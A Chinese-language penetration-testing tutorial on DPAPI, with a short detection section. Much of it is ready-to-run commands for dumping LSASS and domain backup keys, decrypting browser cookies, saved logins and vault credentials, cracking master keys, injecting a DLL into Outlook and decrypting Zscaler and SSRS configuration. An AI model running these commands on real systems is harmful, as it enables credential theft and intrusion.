# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - 提取密码

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>什么是 DPAPI

数据保护 API（DPAPI）主要用于 Windows 操作系统中，对**非对称私钥进行对称加密**，并利用用户或系统机密作为重要的熵来源。这种方法简化了开发者的加密工作：他们可以使用从用户登录机密派生的密钥来加密数据；对于系统加密，则可以使用从系统域身份验证机密派生的密钥， 从而不必由开发者自行管理加密密钥的保护。

使用 DPAPI 最常见的方式是调用 **`CryptProtectData` 和 `CryptUnprotectData`** 函数，应用程序可借此使用当前登录进程的安全上下文来加密和解密数据。默认情况下，只有加密数据的同一用户或系统上下文才能将其解密。<sup>[[2]](#references)[[3]](#references)</sup>

这些函数还接受一个可选的**熵参数**，用于加密和解密。使用可选熵保护的数据，解密时必须提供相同的熵值。<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>用户密钥生成

DPAPI 根据用户凭据派生一个用户专属值（通常称为**预密钥**）。具体的派生方式取决于帐户和操作系统版本。例如，Impacket 会尝试几种路径：一种基于 UTF-16LE 密码的 SHA-1 摘要使用 HMAC-SHA1；另一种基于密码的 MD4/NT 哈希；此外，受保护用户还会使用一条基于 PBKDF2-SHA256 派生的路径。因此，离线工具通常可以从明文密码或可用的 NT 哈希中派生出所需材料。<sup>[[2]](#references)[[10]](#references)</sup>

这一点尤其值得关注，因为如果攻击者能够获取用户的密码哈希，就可以：

- 使用该用户的密钥**解密任何通过 DPAPI 加密的数据**，而无需联系任何 API
- 尝试离线**破解密码**，以生成有效的 DPAPI 密钥

DPAPI 为每个用户维护一个或多个**主密钥**，而不是为每个受保护的数据块都创建一个新的主密钥。每个主密钥都有一个 **GUID**（全局唯一标识符），加密数据块会记录保护它的主密钥。<sup>[[2]](#references)</sup>

主密钥存储在 **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** 目录中，其中 `{SID}` 是用户的安全标识符。主密钥文件包含由用户的**预密钥**保护的材料；对于域用户，还包含由**域备份密钥**保护的恢复材料。<sup>[[2]](#references)</sup>

请注意，**用于加密主密钥的域密钥存储在域控制器上，且永不更改**，因此，如果攻击者能够访问域控制器，就可以获取域备份密钥，并解密该域中所有用户的主密钥。<sup>[[2]](#references)</sup>

加密数据块的标头中包含用于加密其中数据的**主密钥 GUID**。

> [!TIP]
> DPAPI 加密数据块以 **`01 00 00 00`** 开头

查找主密钥：

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

用户的一组主密钥大致如下所示：

![什么是 DPAPI——用户密钥生成：用户的一组主密钥会呈现为这样](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>计算机/系统密钥生成

此密钥用于由计算机加密数据。它基于 **DPAPI_SYSTEM LSA 机密**，这是一种只有 SYSTEM 用户才能访问的特殊密钥。此密钥用于加密需要由系统本身访问的数据，例如计算机级凭据或系统范围的机密。<sup>[[2]](#references)</sup>

请注意，这些密钥**没有域备份**，因此只能在本地访问：

- **Mimikatz** 可以使用以下命令转储 LSA 机密来访问它：`mimikatz lsadump::secrets`
- 该机密存储在注册表中，因此管理员可以**修改 DACL 权限以访问它**。注册表路径为：`HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- 也可以从注册表配置单元离线提取。例如，作为目标计算机上的管理员，保存并导出这些配置单元：

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

然后，在你的分析计算机上，从这些配置单元中恢复 DPAPI_SYSTEM LSA 机密，并用它解密计算机范围的 DPAPI 数据块（例如，受计算机保护的应用程序凭据或 Wi-Fi 配置文件）：

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Veeam 专用 DPAPI 示例：

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>由 DPAPI 保护的数据

受 DPAPI 保护的个人数据包括：

- Windows 凭据
- Internet Explorer 和 Google Chrome 的密码及自动填充数据
- Outlook 和 Windows Mail 等应用程序的电子邮件和内部 FTP 帐户密码
- 共享文件夹、资源、无线网络和 Windows 凭据管理器中的密码，包括加密密钥
- 远程桌面连接、.NET Passport 的密码，以及用于各种加密和身份验证用途的私钥
- 由凭据管理器管理的网络密码，以及使用 CryptProtectData 的应用程序中的个人数据，例如 Skype、MSN Messenger 等
- 注册表中的加密数据块
- ...

系统保护的数据包括：
- Wi-Fi 密码
- ...

计划任务密码是一个独立的 LSA 机密问题。使用 [密码登录类型](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type)注册的任务可以保存用于本地管理员/SYSTEM 恢复的密码；S4U 或交互式令牌任务并不能证明密码已被保存。与仅凭任务的运行身份名称相比，任务主体和登录类型是更可靠的判断依据。

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>主密钥提取选项

- 如果用户拥有域管理员权限，就可以访问**域备份密钥**，以解密域中的所有用户主密钥：

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- 拥有本地管理员权限后，可以**访问 LSASS 内存**，提取所有已连接用户的 DPAPI 主密钥以及 SYSTEM 密钥。

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- 如果用户拥有本地管理员权限，就可以访问**DPAPI_SYSTEM LSA 密钥**，以解密计算机主密钥：

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- 如果已知用户的密码或 NTLM 哈希，就可以**直接解密该用户的主密钥**：

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- 如果你以该用户身份登录，可以通过 RPC 向 DC 请求**用于通过 RPC 解密主密钥的备份密钥**。如果你是本地管理员，且该用户已登录，则可以为此**窃取他的会话令牌**：

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>列出 Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>访问 DPAPI 加密数据

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>查找 DPAPI 加密数据

普通用户的**受保护文件**位于：

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- 也可以尝试将上述路径中的 `\Roaming\` 改为 `\Local\`。

枚举示例：

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) 可以在文件系统、注册表和 B64 数据块中查找 DPAPI 加密数据：<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

请注意，可以使用（来自同一代码库的）[**SharpChrome**](https://github.com/GhostPack/SharpDPAPI)，通过 DPAPI 解密 Cookie 等敏感数据。<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Chromium/Edge/Electron 快速用法（SharpChrome）

- 当前用户：以交互方式解密已保存的登录信息/Cookie（即使 Chrome 127 及更高版本使用了应用绑定 Cookie，也能正常工作，因为在用户上下文中运行时，会从用户的凭据管理器中解析额外密钥）：

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- 离线分析（仅有文件时）。首先从配置文件的“Local State”中提取 AES 状态密钥，然后用它解密 Cookie 数据库：

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- 全域/远程排查（拥有 DPAPI 域备份密钥（PVK）以及目标主机上的管理员权限时）：

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- 如果你拥有用户的 DPAPI 预密钥/凭据密钥（来自 LSASS），就可以跳过密码破解，直接解密配置文件数据：

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

备注
- 较新的 Chrome/Edge 版本可能会使用“应用绑定”加密来存储某些 Cookie。没有额外的应用绑定密钥，就无法离线解密这些特定 Cookie；请在目标用户上下文中运行 SharpChrome，以自动获取该密钥。请参阅下方引用的 Chrome 安全博客文章。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>访问密钥和数据

- **使用 SharpDPAPI**从当前会话的 DPAPI 加密文件中获取凭据：

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **获取凭据相关信息**，例如加密数据和 guidMasterKey。<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **访问主密钥**：

使用 RPC 请求**域备份密钥**，以解密用户的主密钥：
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

**SharpDPAPI**工具还支持这些用于解密主密钥的参数（注意，可以使用`/rpc`获取域备份密钥，使用`/password`提供明文密码，或使用`/pvk`指定 DPAPI 域私钥文件……）：<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **使用主密钥解密数据**：

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

**SharpDPAPI**工具还支持这些用于解密`credentials|vaults|rdg|keepass|triage|blob|ps`的参数（注意，可以使用`/rpc`获取域备份密钥，使用`/password`提供明文密码， 使用`/pvk`指定 DPAPI 域私钥文件，使用`/unprotect`利用当前用户会话……）：<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- 直接使用 DPAPI 预密钥/凭据密钥（无需密码）

如果你能转储 LSASS，Mimikatz 通常会显示一个按登录会话生成的 DPAPI 密钥，即使不知道明文密码，也可用它解密用户的主密钥。将此值直接传递给工具：

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- 使用**当前用户会话**解密数据：

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>使用 Impacket dpapi.py 离线解密

如果你有受害者用户的 SID 和密码（或 NT 哈希），就可以完全离线地使用 Impacket 的 dpapi.py 解密 DPAPI 主密钥和凭据管理器 Blob。<sup>[[10]](#references)[[11]](#references)</sup>

- 识别磁盘上的工件：
  - 凭据管理器 Blob：%APPDATA%\Microsoft\Credentials\<hex>
  - 匹配的主密钥：%APPDATA%\Microsoft\Protect\<SID>\{GUID}

- 如果文件传输工具不稳定，可以在目标主机上对文件进行 Base64 编码，然后复制输出：

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- 使用用户的 SID 和密码/哈希解密主密钥：

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- 使用解密后的主密钥解密凭据 Blob：

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

此流程通常能够恢复应用程序使用 Windows 凭据管理器保存的域凭据，包括管理员帐户（例如 `*_adm`）。

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>处理可选熵（“第三方熵”）

某些应用程序会向`CryptProtectData`传递额外的**熵**值。没有此值，即使知道正确的主密钥，也无法解密 Blob。因此，在目标为以这种方式保护的凭据时，获取熵至关重要（例如 Microsoft Outlook 和某些 VPN 客户端）。

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture)（2022）是一个用户模式 DLL，它会钩取目标进程中的 DPAPI 函数，并透明地记录传入的任何可选熵。以**DLL 注入**模式对`outlook.exe`或`vpnclient.exe`等进程运行 EntropyCapture，会生成一个文件，将每个熵缓冲区与调用进程及 Blob 对应起来。之后可以将捕获的熵提供给 **SharpDPAPI**（`/entropy:`）或 **Mimikatz**（`/entropy:<file>`），以解密数据。<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>离线破解主密钥（Hashcat 和 DPAPISnoop）

从 Windows 10 v1607（2016）开始，Microsoft 引入了 **上下文 3** 主密钥格式。`hashcat` v6.2.6（2023 年 12 月）新增了哈希模式 **22100**（DPAPI 主密钥 v1 上下文 ）， **22101**（上下文 1）和 **22102**（上下文 3），可直接从主密钥文件中利用 GPU 加速破解用户密码。因此，攻击者无需与目标系统交互，即可进行字典攻击或暴力破解。<sup>[[7]](#references)</sup>

`DPAPISnoop`（2024）可自动完成这一过程：

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

该工具还可以解析 Credential 和 Vault 数据块，使用破解出的密钥解密，并导出明文密码。<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>访问其他计算机上的数据

在 **SharpDPAPI 和 SharpChrome** 中，可以指定 **`/server:HOST`** 选项来访问远程计算机的数据。当然，你需要能够访问该计算机；以下示例假设你**已知域备份加密密钥**：

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>SSRS 报表服务器数据库连接

在 SQL Server Reporting Services（SSRS）主机上，`RSReportServer.config` 可能包含用于报表服务器数据库的加密 `<Dsn>`。<sup>[[15]](#references)</sup> SSRS 使用**本地计算机级密钥**保护这些连接设置；而外部报表数据源的凭据则使用报表服务器数据库中的对称密钥加密。<sup>[[14]](#references)</sup>

在报告的案例中，攻击者提取了 `Dsn`，并尝试使用 `ProtectedData.Unprotect` 和 `LocalMachine` 范围解密其经 Base64 解码后的字节。<sup>[[13]](#references)</sup>

如果可以读取保护该配置的计算机上的 SSRS 配置文件，请找到实际实例路径并检查相应值。示例路径适用于 SSRS 2017 及更高版本；计算机级保护不需要 SSRS 服务帐户上下文。<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

`Dsn` 为空或不存在时，此方法没有可解密的内容。<sup>[[15]](#references)</sup>解密后的连接字符串**不**一定包含可重复使用的密码：SSRS 可以使用其服务帐户， 也可以为配置的域帐户分别设置 `LogonUser`、`LogonDomain` 和 `LogonCred`。<sup>[[15]](#references)</sup>仅将加密值复制到另一台计算机，并不能让该计算机获得源主机的保护密钥。<sup>[[14]](#references)</sup>

有关其他 SQL Server 访问途径，请参阅 [MSSQL 渗透测试](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/)。

## <span class="translation-source-anchor" id="other-tools"></span>其他工具

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB) 是一款工具，可自动从 LDAP 目录中提取所有用户和计算机，并通过 RPC 提取域控制器备份密钥。随后，该脚本会解析所有计算机的 IP 地址，并使用 smbclient 连接所有计算机，以获取所有用户的 DPAPI 数据块，再用域备份密钥解密所有内容。

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

利用从 LDAP 提取的计算机列表，即使事先不知道，也能找到每个子网!

### <span class="translation-source-anchor" id="donpapi-2x-2024-05"></span>DonPAPI 2.x（2024-05）

[**DonPAPI**](https://github.com/login-securite/DonPAPI) 可以自动转储受 DPAPI 保护的机密。2.x 版本新增了：<sup>[[9]](#references)</sup>

* 从数百台主机并行收集 Blob
* 解析 **上下文 3** 主密钥并自动集成 Hashcat 破解
* 支持 Chrome 的“应用绑定”加密 Cookie（见下一节）
* 新增 **`--snapshot`** 模式，可反复轮询端点并比较新建的 Blob 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop) 是一款用于解析主密钥/凭据/保管库文件的 C# 解析器，可输出 Hashcat/JtR 格式，并可选择自动调用破解工具。它全面支持 Windows 11 24H1 及更早版本的计算机和用户主密钥格式。<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>常见检测项

- 访问 `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`、`C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` 及其他与 DPAPI 相关目录中的文件。
    - 尤其是通过 **C$** 或 **ADMIN$** 等网络共享进行访问。
- 使用 **Mimikatz**、**SharpDPAPI** 或类似工具访问 LSASS 内存或转储主密钥。
- 事件 **4662**：*对对象执行了操作* – 可与对 **`BCKUPKEY`** 对象的访问相关联。
- 当进程请求 *SeTrustedCredManAccessPrivilege*（凭据管理器）时的事件 **4673/4674**

---
### <span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>2023—2025 年漏洞与生态系统变化

* **CVE-2023-36004 – Windows DPAPI 安全通道欺骗**（2023 年 11 月）。拥有网络访问权限的攻击者可以诱骗域成员检索恶意 DPAPI 备份密钥，从而解密用户主密钥。该漏洞已在 2023 年 11 月累积更新中修补——管理员应确保域控制器和工作站均已安装最新补丁。<sup>[[4]](#references)</sup>
* **Chrome 127“应用绑定”Cookie 加密**（2024 年 7 月）以存储在用户 **凭据管理器**中的额外密钥，取代了传统的纯 DPAPI 保护。如今，离线解密 Cookie 需要 DPAPI 主密钥以及 **经 GCM 封装的应用绑定密钥**。SharpChrome v2.3 和 DonPAPI 2.x 在用户上下文中运行时能够恢复额外密钥。<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>案例研究：Zscaler Client Connector——根据 SID 派生的自定义熵

Zscaler Client Connector 会在 `C:\ProgramData\Zscaler` 下存储多个配置文件（例如 `config.dat`、`users.dat`、`*.ztc`、`*.mtt`、`*.mtc`、`*.mtp`）。每个文件都使用 **DPAPI（计算机范围）** 加密，但供应商提供了**自定义熵**，该熵*在运行时计算*，而非存储在磁盘上。<sup>[[1]](#references)</sup>

熵由以下两个元素重新构建：

1. 嵌入在 `ZSACredentialProvider.dll` 中的硬编码机密。
2. 此配置所属 Windows 帐户的 **SID**。

DLL 实现的算法等效于：

```csharp
byte[] secret = Encoding.UTF8.GetBytes(HARDCODED_SECRET);
byte[] sid    = Encoding.UTF8.GetBytes(CurrentUserSID);

// XOR the two buffers byte-by-byte
byte[] tmp = new byte[secret.Length];
for (int i = 0; i < secret.Length; i++)
    tmp[i] = (byte)(sid[i] ^ secret[i]);

// Split in half and XOR both halves together to create the final entropy buffer
byte[] entropy = new byte[tmp.Length / 2];
for (int i = 0; i < entropy.Length; i++)
    entropy[i] = (byte)(tmp[i] ^ tmp[i + entropy.Length]);
```

由于机密嵌入在可从磁盘读取的 DLL 中，**任何拥有 SYSTEM 权限的本地攻击者都可以为任意 SID 重新生成熵**，并离线解密这些数据块：

```csharp
byte[] blob = File.ReadAllBytes(@"C:\ProgramData\Zscaler\<SID>++config.dat");
byte[] clear = ProtectedData.Unprotect(blob, RebuildEntropy(secret, sid), DataProtectionScope.LocalMachine);
Console.WriteLine(Encoding.UTF8.GetString(clear));
```

解密后会得到完整的 JSON 配置，其中包含每一项**设备安全状态检查**及其预期值——尝试绕过客户端检查时，这些信息非常有价值。

> 提示：其他加密文件（`*.mtt`、`*.mtp`、`*.mtc`、`*.ztc`）使用 DPAPI 保护，**不**包含熵（`16` 个零字节）。因此，获得 SYSTEM 权限后，可以直接使用 `ProtectedData.Unprotect` 解密。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Synacktiv – 你应该信任零信任吗？绕过 Zscaler 安全状态检查](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI 机密：DPAPI 安全分析与数据恢复](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [使用 Mimikatz 和 C++ 读取 DPAPI 加密的机密](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI（数据保护应用程序编程接口）欺骗漏洞](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [增强 Windows 上 Chrome Cookie 的安全性](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture：简易提取 DPAPI 可选熵](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6 发行说明](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub 仓库](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI 项目页面](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy：滥用 AD ACL、破解 KeePassXC Argon2，以及通过 DPAPI 解密获取 DC 管理员权限](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – 用法与选项](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI 现身：AI 在针对组织的真实攻击中的应用](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - 存储加密的报表服务器数据](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - RSReportServer.config 配置文件](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
